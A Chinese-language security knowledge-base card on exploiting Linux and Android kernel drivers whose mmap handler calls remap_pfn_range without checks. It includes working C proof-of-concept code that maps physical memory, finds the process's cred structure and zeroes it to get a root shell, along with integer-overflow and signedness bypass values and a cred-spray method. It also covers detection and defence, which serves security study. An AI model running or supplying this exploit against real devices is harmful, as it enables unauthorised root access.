---
id: binary-pwn-kernel-driver-mmap-handler-remap-pfn-range-cred-scan-lpe
title: 内核驱动 mmap 处理程序 remap_pfn_range 缺校验：用户可控 vma->vm_pgoff 直接当物理页号（或长度不校验/整数溢出/有符号绕过），用户态映射内核物理内存后扫描 cred 结构清零 uid/gid 并写满 capabilities 提权
type: scenario
domain: binary
path: binary/pwn/kernel
technique: kernel-driver-mmap-handler-remap-pfn-range-physical-memory-cred-scan-lpe
tags:
- kernel
- linux
- mmap
- remap-pfn-range
- physical-memory
- cred
- privilege-escalation
- integer-overflow
- signedness
- android
- driver
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1476
  verified_at: '2026-12-21T15:12:08+08:00'
  notes: 已对照原文（译文）核对：remap_pfn_range 两种缺校验写法、无符号整数溢出（mmap2 size=0xfffa000 offset=0xf0006 回绕为 0）、有符号 int 0xf0000000 绕过、cred 8 个连续 uid/gid 清零与 getuid()==0 确认后跳过 4 字节 securebits 写满 5 组 capability 并 execl、约 80% 成功率与 cred spray、SELinux security 字段处理均与原文一致；示例代码中的设备节点名已改为通用占位 /dev/vuln_device；原文未给受影响版本（通用驱动缺陷），未设 affected_versions，cve 留空恰当；dedup=new
url: /docs/binary/pwn/kernel/binary-pwn-kernel-driver-mmap-handler-remap-pfn-range-cred-scan-lpe/
draft: false
kb_aliases:
- 内核驱动 mmap 处理程序任意物理内存映射
- remap_pfn_range vm_pgoff 未校验
- mmap handler 整数溢出绕过
- mmap 有符号整数绕过长度校验
- 物理内存扫描 cred 提权
- cred spray 提权
- Android 内核驱动 mmap 提权
---

## 一句话结论

当内核驱动在 `mmap` 处理程序里调用 `remap_pfn_range(vma, vma->vm_start, vma->vm_pgoff, vma->vm_end - vma->vm_start, vma->vm_page_prot)` 时，若既不校验用户可控的 `vma->vm_pgoff`（被当作物理页号）也不校验映射长度，普通用户进程就能把几乎整个物理内存（含内核代码/数据、所有任务的 `struct cred`）映射进用户空间读写；通过扫描物理内存匹配当前 uid 的 8 个连续 uid/gid 字段、将其清零（失败则恢复继续扫），`getuid()` 变 0 后把后面的 capabilities 全写 `0xffffffff` 并 `execl("/bin/sh")`，即完成从普通用户到 root 的本地提权；长度/偏移校验若写成 `vma_size + offset > 0x10000` 等，还可用整数溢出（`mmap2`）或有符号负值绕过。

## 原理

- **mmap 处理程序与 `remap_pfn_range`**：驱动在 `file_operations.mmap` 里用 `remap_pfn_range(vma, addr, pfn, size, prot)` 把物理页帧号 `pfn` 起、`size` 字节的物理内存映射到用户态 VMA。`vma->vm_pgoff`（即 `mmap` 第 6 个参数 offset ÷ PAGE_SIZE）、`vma->vm_end - vma->vm_start`（映射长度）都由用户传入。
- **两种典型写法的缺陷**：
  1. `remap_pfn_range(vma, vma->vm_start, vma->vm_pgoff, vma->vm_end - vma->vm_start, ...)` —— `vma->vm_pgoff` 被直接当物理页号，用户想映射物理地址 X 就传 `offset = X & ~0xfff`，可遍历整个物理内存；长度也不查。
  2. `remap_pfn_range(vma, vma->vm_start, virt_to_pfn(filp->private_data), vma->vm_end - vma->vm_start, ...)` —— 起点固定为驱动私有缓冲区，但长度不校验：请求超过缓冲区大小（如 0x10000）的 mmap 就映射到缓冲区之后的物理内存。
- **为什么能提权**：内核直接映射区内的物理内存包含所有进程/线程的 `struct cred`。`cred` 开头是 `atomic_t usage`，接着 8 个连续 32 位 kuid/kgid 字段（uid、gid、suid、sgid、euid、egid、fsuid、fsgid），再是 `securebits`（4 字节），然后是 5 个 capability 集合（`cap_inheritable/permitted/effective/bset/ambient`，新内核为 5×u64）。攻击者知道自己当前 uid/gid（`getuid()` 等），因此「8 个连续 dword 都等于当前 uid」就是 cred 结构的特征；写入 0 即把该 cred 变成 root，`getuid()` 返回 0 可作为命中确认（不匹配的伪命中则恢复原值继续扫）。
- **写满 capabilities**：命中后跳过 4 字节 `securebits`，把后续 5 组 capability（10 个 dword）写成 `0xffffffff`，再 `execl("/bin/sh","-",NULL)` 得到 root shell（`/proc/self/status` 的 Uid/Gid 全 0、CapEff 全 f）。
- **整数溢出绕过（校验版本一）**：`unsigned int vma_size = vma->vm_end - vma->vm_start; unsigned int offset = vma->vm_pgoff << PAGE_SHIFT; if (vma_size + offset > 0x10000) fail;` —— 32 位无符号加法可回绕。32 位进程用 `mmap2` 传 `size=0xfffa000`、`offset=0xf0006`：`offset = 0xf0006000`，`vma_size + offset = 0x100000000` 溢出为 `0`，通过检查后 `remap_pfn_range` 以 `vma_size=0xfffa000` 映射近 4GB。mmap2 在 64 位内核的 32 位兼容系统调用表里存在（64 位进程用不到）。
- **有符号整数绕过（校验版本二）**：`int vma_size` / `int offset` + `if (vma_size > 0x10000 || offset < 0 || offset > 0x1000 || vma_size + offset > 0x10000)` —— 传 `vma_size = 0xf0000000`（作为有符号 int 为负）使所有 `>` 比较为假，`remap_pfn_range` 的 len 参数仍按实际 `vm_end - vm_start = 0xf0000000` 生效，得到巨大映射。
- **SELinux/安全模块**：cred 中的 `security` 字段指向 LSM 安全结构（SELinux 为 `task_security_struct`：osid/sid/exec_sid/create_sid/keycreate_sid/sockcreate_sid）；若只改 uid/gid，SELinux 仍会拦截。可把 `security` 指针指向用户可控的伪结构（全 0 SID，或不支持 SMAP 的架构上指向用户态映射），不断调 SID 值并触发「重新加载 SELinux 策略」等操作尝试置为 permissive。

## 触发条件

- 目标为 Linux 内核驱动（含 Android 厂商驱动）暴露可被普通用户打开的设备节点（`open("/dev/XXX", O_RDWR)` 或 O_RDONLY），其 `mmap` 处理程序存在上述任一缺陷：`vma->vm_pgoff`/长度未校验、`remap_pfn_range` 参数由用户直接决定、长度校验有整数溢出或有符号比较缺陷。
- 映射目标物理内存区间内包含调用进程（或其后代）的 `cred` 结构；大映射时覆盖不全可用 cred spray（fork 大量子进程）弥补。
- 进程可创建 MAP_SHARED 映射并具备 PROT_WRITE（提权写需要设备以可写方式打开，或 `vm_page_prot` 允许写）。
- 目标内核的 kuid/kgid 为 32 位且无其它强 LSM 策略拦截（有 SELinux 时需进一步处理 `cred->security`）。

## 利用步骤

1. 逆向驱动 `mmap` 处理程序，确认 `remap_pfn_range` 的 `pfn`、`size` 来源及是否存在校验（关注 bitmask、移位、`+` 比较）。
2. 构造最大映射：`mmap(0x42424000, 0xf0000000, PROT_READ|PROT_WRITE, MAP_SHARED, fd, 0)`（起点物理 0），从 `/proc/self/maps` 确认 `rw-s` 映射区间；`/proc/iomem` 看覆盖了哪些物理内存（本例未覆盖 4GB 以上的 System RAM）。
3. 扫描：以 `unsigned int *addr` 遍历映射区，若连续 8 个 dword 都等于 `getuid()` 视为候选 `cred`，逐个尝试清零这 8 个字段。
4. 清零后立刻 `getuid()`：若为 0 即命中本进程 cred（打印 GOT ROOT）；否则把这 8 个字段恢复为 uid，继续向后扫描。
5. 命中后 `credIt += 1` 跳过 `securebits`，把后续 5 组 capability（10 个 dword）写成 `0xffffffff`，`execl("/bin/sh","-",NULL)`。
6. 命中率不足时做 cred spray：fork 100~1000 个子进程生成大量 cred，各自检查 `getuid()`，任一成功即通知父进程并停扫。
7. 校验绕过（按驱动写法选用）：整数溢出用 32 位 `mmap2(size=0xfffa000, offset=0xf0006)`；有符号用 `vma_size=0xf0000000` 的映射长度（或按驱动实际比较语义调整 offset/size）。

## PoC

```c
/* 映射物理 0 起 0xf0000000 字节，扫描 cred 并清零 uid/gid */
int fd = open("/dev/vuln_device", O_RDWR);
unsigned long size = 0xf0000000, mmapStart = 0x42424000;
unsigned int *addr = mmap((void*)mmapStart, size, PROT_READ|PROT_WRITE, MAP_SHARED, fd, 0);

unsigned int uid = getuid(), i = 0;
while ((unsigned long)addr < (mmapStart + size - 0x40)) {
    i = 0;
    if (addr[i]==uid && addr[i+1]==uid && addr[i+2]==uid && addr[i+3]==uid &&
        addr[i+4]==uid && addr[i+5]==uid && addr[i+6]==uid && addr[i+7]==uid) {
        for (i = 0; i < 8; i++) addr[i] = 0;          /* uid..fsgid 全清零 */
        if (getuid() == 0) {                          /* 命中本进程 cred */
            i = 9;                                    /* 跳过 8 个 id + securebits */
            for (int k = 0; k < 10; k++) addr[i + k] = 0xffffffff; /* 5 组 capability */
            execl("/bin/sh", "-", (char *)NULL);
        } else {
            for (i = 0; i < 8; i++) addr[i] = uid;    /* 伪命中，恢复后继续 */
        }
    }
    addr++;
}
```

```c
/* 整数溢出绕过（unsigned int 校验版）：32 位进程 mmap2 */
mmap2((void*)0x42424000, 0xfffa000, PROT_READ|PROT_WRITE, MAP_SHARED, fd, 0xf0006);
/* vma_size+offset = 0xfffa000 + 0xf0006000 = 0x100000000 —— 回绕为 0 通过检查 */
```

原文实测输出：`[+] Found cred structure! ... [7]` → `[+] GOT ROOT!`，`id` 显示 `uid=0(root)`，`/proc/self/status` 中 Uid/Gid 全 0、CapEff `ffffffffffffffff`；5 次中约 4 次成功（约 80%），失败因映射未覆盖全部 System RAM，原文建议用 cred spray 解决。

## 变体与关联

- 校验写法变体：`offset = vma->vm_pgoff << PAGE_SHIFT` 后做掩码/加减（如 `offset & 0xfffff`、`offset *= 2`）再进 `remap_pfn_range`，仍可能被选值绕过；应同时 fuzz `offset` 和 `size` 两个输入（原文 5.1）。
- 同类可被滥用的映射函数：`vm_insert_page`、`vm_insert_pfn`、`vm_insert_pfn_prot`、`vm_iomap_memory`、`io_remap_pfn_range`、`remap_vmalloc_range_partial`、`remap_vmalloc_range`；`remap_pfn_range` 除了 mmap 处理程序也可能在 `ioctl` 里被调用。
- 可利用的注册面：除字符设备外，proc、sysfs、debugfs、自定义文件系统、socket 等都是文件描述符来源。
- 空 mmap 处理程序（只 return 0 不映射）会让 VMA 无物理页，访问时 SIGBUS 或（某些 3.10 arm/arm64 Android 内核）内核 panic——属崩溃类问题，不是提权。
- 关联卡：[[binary-pwn-kernel-d3kshrm-vm-fault-pgoff-offbyone-mremap-cross-cache]]（fault 处理程序越界指针对 flag 的另一路利用）、[[binary-pwn-kernel-linux-qemu-gdb-null-deref-stack-overflow-ret2usr-demo]]（内核模块 mmap 0 页相关入门）、[[binary-pwn-kernel-ret2dir-physmap-spray-rop-commit-creds]]（physmap 相关提权另一思路）。

## 检测与防御

- 驱动侧：`mmap` 处理程序必须校验 `vma->vm_pgoff`（白名单区间）与 `vma_end - vma_start`（上限），校验用无符号且防溢出（如 `size <= dev_buf_size && offset <= dev_buf_size - size`，避免 `a + b > c` 形式）；只允许映射设备自己的缓冲区（用 `remap_pfn_range` 固定 `virt_to_pfn(private_data)` 并限制 size），不要直接把 `vm_pgoff` 当物理页号；设置 `vm_ops->mremap` 或 `VM_DONTEXPAND`/`VM_DONTDUMP` 等标志防止 VMA 被扩展。
- 内核侧：启用 `CONFIG_STRICT_DEVMEM`、SELinux 等 LSM、`CONFIG_CPU_SUP_*` 相关页表隔离；限制非特权进程设备节点权限。
- 检测：用户进程 mmap 超大映射（如 GB 级、从低物理地址起）后顺序扫描并写内存的模式；`mmap2` 传入使 `size + (offset<<12)` 溢出的参数；同一进程反复 fork 大量子进程检查 `getuid()`（cred spray 特征）；`/proc/<pid>/status` 中 Uid 突变为 0 但 executable 非 suid。
